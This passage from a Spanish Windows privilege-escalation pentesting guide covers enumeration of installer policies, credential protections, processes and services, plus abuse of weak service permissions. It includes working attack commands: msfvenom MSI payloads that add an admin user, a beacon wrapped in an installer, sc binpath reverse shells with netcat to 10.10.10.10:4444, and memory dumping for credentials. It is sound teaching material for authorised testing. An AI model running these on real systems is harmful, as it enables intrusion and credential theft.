reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Cargas útiles de Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Si tiene una sesión de Meterpreter, puede automatizar esta técnica con el módulo **`exploit/windows/local/always_install_elevated`**

### PowerUP

Use el comando `Write-UserAddMSI` de PowerUp para crear en el directorio actual un binario MSI de Windows que permita escalar privilegios. Este script genera un instalador MSI precompilado que solicita agregar un usuario o grupo (por lo que necesitará acceso a la interfaz gráfica):

```
Write-UserAddMSI
```

Ejecute el binario creado para escalar privilegios.

### MSI Wrapper

Lea este tutorial para aprender a crear un envoltorio MSI con esta herramienta. Tenga en cuenta que puede envolver un archivo «**.bat**» si **solo** quiere **ejecutar** **líneas de comandos**.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Crear un MSI con WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Crear un MSI con Visual Studio

- **Genere** con Cobalt Strike o Metasploit una **nueva carga útil TCP para Windows EXE** en `C:\privesc\beacon.exe`
- Abra **Visual Studio**, seleccione **Crear un proyecto nuevo** y escriba «installer» en el cuadro de búsqueda. Seleccione el proyecto **Asistente para configuración** y haga clic en **Siguiente**.
- Asigne un nombre al proyecto, por ejemplo, **AlwaysPrivesc**; use **`C:\privesc`** como ubicación, seleccione **colocar la solución y el proyecto en el mismo directorio** y haga clic en **Crear**.
- Siga haciendo clic en **Siguiente** hasta llegar al paso 3 de 4 (elegir los archivos que se incluirán). Haga clic en **Agregar** y seleccione la carga útil Beacon que acaba de generar. Luego, haga clic en **Finalizar**.
- Resalte el proyecto **AlwaysPrivesc** en el **Explorador de soluciones** y, en **Propiedades**, cambie **TargetPlatform** de **x86** a **x64**.
  - Hay otras propiedades que puedes cambiar, como **Autor** y **Fabricante** , que pueden hacer que la aplicación instalada parezca más legítima.
- Haz clic con el botón derecho en el proyecto y selecciona **Ver > Acciones personalizadas**.
- Haz clic con el botón derecho en **Instalar** y selecciona **Agregar acción personalizada**.
- Haz doble clic en **Carpeta de la aplicación**, selecciona el archivo **beacon.exe** y haz clic en **Aceptar**. Esto garantizará que la carga útil del beacon se ejecute en cuanto se inicie el instalador.
- En **Propiedades de acciones personalizadas**, cambia **Run64Bit** a **True**.
- Por último, **compílalo**.
  - Si aparece la advertencia `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, asegúrate de establecer la plataforma en x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Instalación de MSI

Para ejecutar la **instalación** del archivo malicioso `.msi` en **segundo plano:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Para explotar esta vulnerabilidad, puedes usar: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus y detectores

### <span class="translation-source-anchor" id="audit-settings"></span>Configuración de auditoría

Esta configuración determina qué se **registra**, así que debes prestarle atención.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding: es útil saber adónde se envían los registros.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** está diseñado para la **administración de las contraseñas de administrador locales**, y garantiza que cada contraseña sea **única, aleatoria y se actualice periódicamente** en los equipos unidos a un dominio. Estas contraseñas se almacenan de forma segura en Active Directory y solo pueden acceder a ellas los usuarios a los que se hayan otorgado permisos suficientes mediante ACL, lo que les permite ver las contraseñas de administrador local si están autorizados.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Si está activo, **las contraseñas en texto sin formato se almacenan en LSASS** (Local Security Authority Subsystem Service).\
[**Más información sobre WDigest en esta página**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Protección de LSA

A partir de **Windows 8.1**, Microsoft introdujo una protección mejorada para la Autoridad de seguridad local (LSA) a fin de **bloquear** los intentos de procesos no confiables de **leer su memoria** o inyectar código, lo que refuerza aún más la seguridad del sistema.\
[**Más información sobre la protección de LSA aquí**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Credential Guard

**Credential Guard** se introdujo en **Windows 10**. Su objetivo es proteger las credenciales almacenadas en un dispositivo frente a amenazas como los ataques Pass-the-Hash. [**Aquí encontrarás más información sobre Credential Guard.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Credenciales almacenadas en caché

Las **credenciales de dominio** son autenticadas por la **Autoridad de seguridad local** (LSA) y utilizadas por los componentes del sistema operativo. Cuando un paquete de seguridad registrado autentica los datos de inicio de sesión de un usuario, normalmente se establecen las credenciales de dominio de ese usuario.\
[**Aquí encontrarás más información sobre las credenciales almacenadas en caché**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Usuarios y grupos

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Enumerar usuarios y grupos

Comprueba si alguno de los grupos a los que perteneces tiene permisos interesantes

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Grupos privilegiados

Si **perteneces a algún grupo privilegiado, es posible que puedas escalar privilegios**. Aquí encontrarás información sobre los grupos privilegiados y cómo aprovecharlos para escalar privilegios:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulación de tokens

**Obtén más información** sobre qué es un **token** en esta página: [**Tokens de Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Consulta la siguiente página para **obtener información sobre tokens interesantes** y cómo aprovecharlos:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Usuarios conectados / Sesiones

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Carpetas de inicio

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Directiva de contraseñas

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Obtener el contenido del portapapeles

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Procesos en ejecución

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Permisos de archivos y carpetas

En primer lugar, al enumerar los procesos, **busca contraseñas en la línea de comandos del proceso**.\
Comprueba si puedes **sobrescribir algún binario en ejecución** o si tienes permisos de escritura en la carpeta del binario para aprovechar posibles [**ataques de secuestro de DLL**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Comprueba siempre si hay [**depuradores de Electron/CEF/Chromium** en ejecución; podrías aprovecharlos para escalar privilegios](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Un proceso que escucha conexiones de depuración puede durar poco, así que no encontrarlo en una captura pasiva de puertos no demuestra que nunca haya estado expuesto. Relaciona cualquier proceso que observes escuchando conexiones con su PID, el propietario del proceso y la capacidad del usuario con menos privilegios para acceder a él; el nombre de una aplicación o una opción de depuración, por sí solos, no demuestran que sea posible ejecutar código entre usuarios. Mantén la enumeración rutinaria en modo pasivo en lugar de enviar comandos al depurador.

**Comprobar los permisos de los archivos binarios de los procesos**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Comprobación de los permisos de las carpetas de los binarios de los procesos (**[**secuestro de DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Directorios de preprocesadores dinámicos de Snort

Snort 2 puede cargar bibliotecas compartidas desde un directorio `dynamicpreprocessor directory` declarado en la configuración seleccionada con `snort.exe -c <config>`. En el caso de una tarea programada o un servicio que ejecute Snort con otra cuenta, inspecciona esa configuración concreta y la ACL del directorio de módulos declarado. Si tu token permite crear archivos allí, la ruta debe revisarse como posible vía de ejecución de código la próxima vez que esa tarea o servicio cargue módulos. Verifica los privilegios efectivos de la cuenta de ejecución, la configuración activa, la compatibilidad de los módulos y cualquier restricción de denegación o uso compartido; que un directorio permita escritura no demuestra por sí solo una escalada. [La documentación de los preprocesadores dinámicos de Snort](https://www.snort.org/documents/dpx-readme) describe la carga de módulos en tiempo de ejecución.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Servicio web con privilegios elevados y una raíz de documentos con permisos de escritura

En una instalación de Apache para Windows, compara la ruta del ejecutable del servicio y la cuenta con la que se ejecuta con el `DocumentRoot` de su `httpd.conf` activo. En una disposición convencional de XAMPP, inspecciona `C:\xampp\apache\conf\httpd.conf` y la ACL de la raíz de documentos configurada, que suele ser `C:\xampp\htdocs`. Si un usuario con menos privilegios puede crear archivos en esa raíz mientras Apache se ejecuta como `LocalSystem`, la ejecución de código del lado del servidor podría cruzar el límite de privilegios del host. Confirma que el servicio se esté ejecutando, que se sirva la ruta exacta y que un controlador del lado del servidor procese el tipo de archivo; que la raíz permita escritura solo demuestra que se pueden crear archivos. Inspecciona las ACL sin escribir un archivo de prueba:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

En una instalación convencional de WAMP, el servicio puede apuntar a un `C:\wamp64\bin\apache\apache*\bin\httpd.exe` versionado (o a `C:\wamp\...` en una instalación de 32 bits), con la configuración en `conf\httpd.conf`, junto a él, y una raíz predeterminada `C:\wamp64\www` o `C:\wamp\www`. Comprueba conjuntamente la imagen exacta del servicio, la identidad con la que se ejecuta, el `DocumentRoot` efectivo (incluida la expansión de `${INSTALL_DIR}` y las sobrescrituras de los hosts virtuales) y la ACL de la raíz. Que un directorio de WAMP permita escritura no demuestra que Apache se ejecute como `SYSTEM` ni que ejecute el archivo enviado. [La documentación de Apache explica cómo un servicio de Windows selecciona su configuración](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Raíz de IIS con permisos de escritura e identidad de red del grupo de aplicaciones

En IIS, vincula un directorio físico con permisos de escritura a un **sitio o aplicación activo** en `applicationHost.config` y, después, identifica el grupo configurado y el controlador del lado del servidor. El código ubicado en un directorio servido se ejecuta como el grupo solo si IIS procesa ese tipo de archivo y la ruta es accesible. Comprueba el acceso efectivo del usuario actual para crear archivos, el estado de ejecución del sitio, el controlador y las sobrescrituras por ruta antes de considerar que un directorio con permisos de escritura permite ejecutar código.

La compilación dinámica de ASP.NET presenta otra ruta que conviene revisar: los archivos generados en el directorio de compilación de la aplicación. La ubicación predeterminada es un directorio `Temporary ASP.NET Files` dentro de la instalación de .NET Framework correspondiente, pero `<compilation tempDirectory>` de la aplicación puede cambiarla. [Microsoft documenta la ubicación y los subdirectorios específicos de cada aplicación](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) y [recomienda aislar los directorios de compilación cuando los grupos de aplicaciones no confían entre sí](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Si un token con menos privilegios puede modificar el código fuente generado en la caché de la aplicación **específica** , determina si esa aplicación lo vuelve a compilar con una [identidad de proceso de trabajo](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) con más privilegios. Un ACL de archivo o directorio por sí solo no demuestra la ejecución de código: correlaciona la caché con la aplicación activa, el token efectivo y el ACL, la configuración de compilación, la identidad del proceso y el momento de cualquier recompilación. Revisa los metadatos en modo de solo lectura; no provoques la compilación ni modifiques archivos de la caché durante la enumeración.

Un grupo de IIS configurado como `ApplicationPoolIdentity` o `NetworkService` suele autenticarse en los recursos del dominio como la **cuenta del equipo anfitrión**, aunque su token local pueda tener pocos privilegios. `LocalSystem` ya tiene muchos privilegios localmente y también usa la cuenta del equipo en la red; `LocalService` normalmente presenta credenciales de red anónimas. Un grupo `SpecificUser` usa en su lugar la cuenta configurada. [Microsoft documenta estos tipos de identidad](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) y [la identidad de red del grupo de aplicaciones](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Si se omite la configuración de identidad, se pueden heredar los valores predeterminados del grupo, que varían según la generación de IIS; por eso, determina la configuración efectiva en lugar de adivinarla por el nombre del grupo. Si la ejecución de código llega a un grupo con identidad de red de cuenta de equipo, evalúa los permisos de directorio de ese **equipo específico** . [DCSync](../active-directory-methodology/dcsync.md) requiere permisos de replicación en el contexto de nombres del dominio; un ticket de cuenta de equipo o el rol del host por sí solos no los demuestran. La enumeración pasiva debe revisar la configuración y los ACL sin cargar archivos, realizar autenticaciones de red ni solicitar tickets.

En un controlador ASP.NET legible que inicia un proceso auxiliar, sigue cualquier valor derivado de la solicitud a través de la autenticación, el descifrado, la validación y la construcción del comando. Un controlador que concatena un token decodificado en `ProcessStartInfo("cmd", "/c ...")` puede permitir que los metacaracteres del shell modifiquen el comando; [Microsoft documenta los caracteres especiales de `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Determina que una persona que llama sin confianza pueda realmente influir en el valor decodificado y llegar al controlador; después, determina la identidad efectiva del grupo de aplicaciones o la identidad suplantada, y la identidad del proceso secundario. Una línea de código fuente legible, un servicio de escucha en localhost o una debilidad en el formato del token por sí solos no demuestran la ejecución de comandos con privilegios. Revisa el código fuente y la configuración del grupo sin enviar solicitudes falsificadas ni ejecutar el proceso auxiliar durante la enumeración pasiva.

En un servicio PHP en Windows, una ruta controlada por la solicitud que se pasa a [`include` o `require`](https://www.php.net/manual/en/function.include.php) puede evaluar un archivo PHP modificable por un usuario con menos privilegios bajo la identidad del proceso de trabajo. Confirma que la solicitud pueda llegar a esa instrucción, que la ruta resuelta apunte a un archivo que el usuario con menos privilegios pueda modificar y que el proceso de trabajo pueda leer, que las restricciones de rutas de PHP aplicables permitan la inclusión y que el proceso de trabajo se ejecute realmente con más privilegios. Un servicio de escucha en loopback o un archivo modificable por sí solos no demuestran esta cadena; inspecciona el código fuente, la identidad del servicio y los ACL de los archivos sin invocar el endpoint durante la enumeración pasiva.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Extracción de contraseñas de la memoria

Puedes crear un volcado de memoria de un proceso en ejecución con **procdump** de Sysinternals. Servicios como FTP tienen las **credenciales en texto sin cifrar en la memoria**; intenta volcar la memoria y leer las credenciales.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Aplicaciones de interfaz gráfica inseguras

**Las aplicaciones que se ejecutan como SYSTEM pueden permitir que un usuario inicie CMD o explore directorios.**

Ejemplo: «Ayuda y soporte técnico de Windows» (Windows + F1), busca «símbolo del sistema» y haz clic en «Haz clic para abrir el símbolo del sistema»

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Importación de archivos de proyecto con privilegios

Una aplicación que abre automáticamente proyectos desde un directorio de carga modificable por usuarios con menos privilegios cruza un límite de confianza de entrada bajo la cuenta del importador. Revisa la **ruta exacta con permisos de escritura**, el proceso o la tarea que la abre, su identidad efectiva y la compilación del analizador. Un [problema histórico al abrir o restaurar proyectos de Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) permitía entidades externas XML en los metadatos del proyecto; una entidad de red en Windows podía provocar una autenticación desde la cuenta que importa si las [políticas de SMB saliente y NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) lo permiten. Eso es un indicio de exposición de credenciales, no de acceso inmediato como administrador: la respuesta debe poder utilizarse mediante una vía autorizada o vulnerable independiente, y las versiones actuales deben evaluarse según su estado real de parches. No abras un proyecto manipulado durante el reconocimiento pasivo; inspecciona el flujo de importación y las ACL.

## <span class="translation-source-anchor" id="services"></span>Servicios

El derecho [`SC_MANAGER_CREATE_SERVICE` del objeto del Administrador de control de servicios (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) es independiente de los derechos sobre un servicio existente. Una solicitud de acceso de solo lectura [`OpenSCManager` satisfactoria](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) para ese derecho es un indicio que conviene revisar, no una prueba de que se pueda ejecutar un servicio nuevo. [`CreateService` devuelve un identificador](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) con el acceso al servicio solicitado al crearlo; volver a abrir el servicio más tarde implica una comprobación de acceso independiente y puede fallar aunque se pudiera utilizar el identificador original. Verifica por separado el token local o remoto efectivo, los derechos concedidos al identificador, la cuenta del servicio, la política de inicio y la ruta del ejecutable. No crees ni inicies un servicio durante el reconocimiento pasivo.

Para una vía remota de instalación de servicios, relaciona esos derechos de SCM con un recurso compartido en el destino en el que **el mismo inicio de sesión de red** pueda escribir, la ACL NTFS subyacente y una ruta local al ejecutable que la cuenta del servicio pueda ejecutar. Una cuenta que no sea de administrador puede cruzar este límite si existen tanto derechos de SCM inusualmente amplios como una vía para colocar archivos; no es imprescindible disponer de un recurso compartido administrativo. El acceso de escritura al recurso compartido por sí solo, o un indicio aislado de permisos para crear servicios en SCM, no demuestra que el nuevo servicio pueda iniciarse con una identidad de mayores privilegios.

Un servicio existente puede invocar un ejecutable auxiliar al iniciarse, detenerse o durante otro evento de su ciclo de vida, aunque dicho auxiliar no figure en su `ImagePath`. Si el nombre del auxiliar se resuelve en un directorio modificable por un usuario con menos privilegios y el servicio se ejecuta con una identidad de mayores privilegios, la ausencia del archivo auxiliar podría permitir reemplazarlo, según las circunstancias. Confirma el **código real del servicio o la invocación documentada del auxiliar**, la ruta resuelta del ejecutable y el orden de búsqueda, los permisos para crear directorios, la identidad del servicio y la disponibilidad de un desencadenador del ciclo de vida. Un directorio de servicio con permisos de escritura o un archivo ausente, por sí solos, no demuestran que el servicio cargue ese archivo; la revisión pasiva no debería iniciar ni detener el servicio.

En un servicio existente, [`SERVICE_START` permite proporcionar argumentos a `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); es distinto de [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Revise el código o la interfaz documentada del servicio antes de considerar que el permiso de inicio es algo más que un derecho de control. Si usa un argumento elegido por quien lo invoca como ruta de registro o exportación, verifique la identidad del servicio, el flujo exacto del argumento a la escritura, las restricciones de ruta y los permisos del **archivo creado**. Una escritura en un directorio protegido solo puede convertirse en una escalada si hay un consumidor o cargador privilegiado independiente que acepte ese archivo; un registro en el que se pueda escribir o el derecho de inicio, por sí solos, no bastan. El inventario pasivo no debe iniciar el servicio ni crear un archivo de prueba.

En un agente de supervisión NSClient++, un archivo `nsclient.ini` legible es una **pista para revisar la configuración**: puede contener credenciales web, mientras que `boot.ini` puede redirigir la configuración a otra ubicación. Compruebe la cuenta real del servicio, el oyente WEB y la política de acceso, y si el rol autenticado puede cambiar la configuración o los scripts. La ejecución con privilegios requiere además `CheckExternalScripts` (u otra vía de ejecución habilitada), un permiso efectivo para registrar o modificar un comando y un desencadenador que lo ejecute con la identidad del servicio. Un oyente limitado a loopback puede seguir siendo accesible para un usuario local, pero la ruta del archivo, la contraseña o el oyente por sí solos no demuestran que existan esos permisos. Revise los metadatos y los permisos sin mostrar secretos ni invocar la API web durante la enumeración pasiva. Consulte la [estructura de archivos de NSClient++](https://nsclient.org/docs/concepts/file-layout/), las [directrices de seguridad de web y scripts](https://nsclient.org/docs/setup/securing/) y la [configuración de scripts externos](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

En un servicio cuyo `ImagePath` es `nssm.exe`, inspeccione la cuenta real con la que se ejecuta el servicio y su valor `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM almacena allí la aplicación secundaria](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), mientras que `AppDirectory` es el directorio de trabajo configurado. Compruebe los permisos ACL del ejecutable secundario y de su directorio principal antes de considerar que los permisos del contenedor representan todo el límite de seguridad del servicio. Un punto de conexión WCF o SOAP local expuesto por ese proceso secundario es una pista independiente para revisar: confirme que el usuario con menos privilegios puede acceder al oyente, que la operación exacta acepta su entrada y que el proceso secundario del servicio ejecuta la operación insegura con una identidad de nivel superior. La cuenta del servicio, una URL de punto de conexión o una ruta con permisos de escritura, por sí solas, no demuestran una escalada; evite invocar operaciones del servicio durante la enumeración pasiva.

En una operación WCF personalizada, rastree cualquier cadena controlada por quien la invoca hasta los entornos de ejecución de PowerShell. [`Pipeline.Commands.AddScript` agrega texto de script](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), y [`Pipeline.Invoke` ejecuta la canalización](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Un [`netTcpBinding` con credenciales de transporte de Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentica al cliente, pero la autorización para invocar esa operación **específica** y la identidad efectiva del entorno de ejecución deben comprobarse por separado. Una ruta desde la entrada de un usuario con menos privilegios hasta `AddScript`, ejecutada con una identidad de servicio de nivel superior, constituye un límite de ejecución de código; un puerto en escucha, un cliente autenticado o un método sin uso en un ensamblado no relacionado no lo demuestran por sí solos. Revise estáticamente el servicio implementado, el contrato, la autorización y la configuración de suplantación, sin invocar el punto de conexión durante la enumeración.

Los desencadenadores de servicios permiten que Windows inicie un servicio cuando se producen ciertas condiciones (actividad en una canalización con nombre o un punto de conexión RPC, eventos ETW, disponibilidad de IP, llegada de dispositivos, actualización de GPO, etc.). Incluso sin derechos SERVICE_START, a menudo se pueden iniciar servicios privilegiados activando sus desencadenadores. Aquí puede consultar técnicas de enumeración y activación:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Servicio del recopilador de diagnósticos de Visual Studio

Las instalaciones de Visual Studio con herramientas de C/C++ pueden incluir `VSStandardCollectorService150`, un servicio de diagnóstico configurado para ejecutarse como `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) utilizó una unión de directorios y una carrera con un enlace del administrador de objetos para redirigir un restablecimiento de la DACL del servicio. La escalada demostrada también requería una ruta de reparación MSI utilizable del proveedor WMI de Visual Studio Setup y su destino `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. El componente se corrigió en enero de 2024.

Para un análisis preliminar pasivo, inspecciona la cuenta y la ruta del binario de ese servicio, comprueba si existe la ruta del compilador de Setup WMI y verifica el estado de los parches del componente instalado. La presencia de una entrada de servicio, una versión del producto Visual Studio o un archivo del compilador, por sí sola, no demuestra que el equipo sea vulnerable. La inspección no requiere iniciar el servicio ni ejecutar una reparación.

Obtener una lista de servicios:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Permisos

Puedes usar **sc** para obtener información de un servicio

```bash
sc qc <service_name>
```

Se recomienda disponer del binario **accesschk** de _Sysinternals_ para comprobar el nivel de privilegios necesario para cada servicio.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Se recomienda comprobar si «Authenticated Users» puede modificar algún servicio:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Puedes descargar accesschk.exe para XP desde aquí](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Habilitar el servicio

Si aparece este error (por ejemplo, con SSDPSRV):

_Se ha producido el error del sistema 1058._\
_El servicio no se puede iniciar porque está deshabilitado o porque no tiene ningún dispositivo habilitado asociado._

Puedes habilitarlo con

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Ten en cuenta que el servicio upnphost depende de SSDPSRV para funcionar (en XP SP1)**

**Otra solución alternativa** a este problema es ejecutar:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modificar la ruta del binario del servicio**

En el escenario en el que el grupo «Authenticated users» posee **SERVICE_ALL_ACCESS** sobre un servicio, es posible modificar el binario ejecutable del servicio. Para modificarlo y ejecutarlo, usa **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Reiniciar el servicio

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Se pueden escalar privilegios mediante varios permisos:

- **SERVICE_CHANGE_CONFIG**: permite reconfigurar el binario del servicio.
- **WRITE_DAC**: permite reconfigurar los permisos, lo que posibilita cambiar la configuración del servicio.
- **WRITE_OWNER**: Permite adquirir la propiedad y reconfigurar los permisos.
- **GENERIC_WRITE**: Hereda la capacidad de cambiar las configuraciones del servicio.
- **GENERIC_ALL**: También hereda la capacidad de cambiar las configuraciones del servicio.

Para detectar y explotar esta vulnerabilidad, se puede utilizar _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Permisos débiles en los binarios de servicios

Si un servicio se ejecuta como **`LocalSystem`**, **`LocalService`**, **`NetworkService`** o con una cuenta de dominio con privilegios, pero **los usuarios con pocos privilegios pueden modificar el archivo EXE del servicio o su carpeta contenedora**, a menudo se puede secuestrar el servicio **reemplazando el binario y reiniciando el servicio**.

**Comprueba si puedes modificar el binario que ejecuta un servicio** o si tienes **permisos de escritura en la carpeta** donde se encuentra el binario ([**secuestro de DLL**](dll-hijacking/index.html)).\
Puedes obtener todos los binarios que ejecuta un servicio usando **wmic** (no en system32) y comprobar tus permisos con **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

También puedes usar **sc** e **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Busca ACL peligrosas concedidas a **`Everyone`**, **`BUILTIN\Users`** o **`Authenticated Users`**, especialmente **`(F)`**, **`(M)`**, o **`(W)`** en el ejecutable del servicio o en el directorio que lo contiene. Un procedimiento práctico de abuso es:<sup>[[27]](#references)</sup>

1. Confirma la cuenta del servicio y la ruta del ejecutable con `sc qc <service_name>`.
2. Confirma que se puede escribir en el binario con `icacls <path>`.
